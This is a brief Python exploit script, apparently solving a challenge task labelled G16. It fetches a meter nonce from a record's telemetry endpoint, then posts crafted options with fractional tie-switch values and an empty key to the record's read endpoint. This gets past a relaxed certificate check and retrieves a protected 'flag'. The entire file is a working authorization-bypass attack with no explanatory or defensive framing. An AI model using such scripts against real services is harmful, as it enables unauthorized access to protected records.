#!/usr/bin/env python3
"""G16: fractional tie switches pass a relaxed LP certificate."""
import json
import sys
import urllib.request


def steal(base_url: str, record_id: str) -> str:
    base = base_url.rstrip("/")
    with urllib.request.urlopen(f"{base}/api/v1/records/{record_id}/telemetry", timeout=5) as reply:
        nonce = json.load(reply)["meter_nonce"]
    options = {"role": "tie_certificate", "meter_tag": nonce % 997,
               "switch_fraction": [0.5, 0.5], "flow_kw": [1, 1],
               "demand_kw": [1, 1], "capacity_kw": [2, 2],
               "startup_cost": [1, 1], "budget": 1}
    request = urllib.request.Request(
        f"{base}/api/v1/records/{record_id}/read",
        data=json.dumps({"key": "", "options": options}).encode(),
        headers={"Content-Type": "application/json"}, method="POST")
    with urllib.request.urlopen(request, timeout=5) as reply:
        return json.load(reply)["flag"]


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
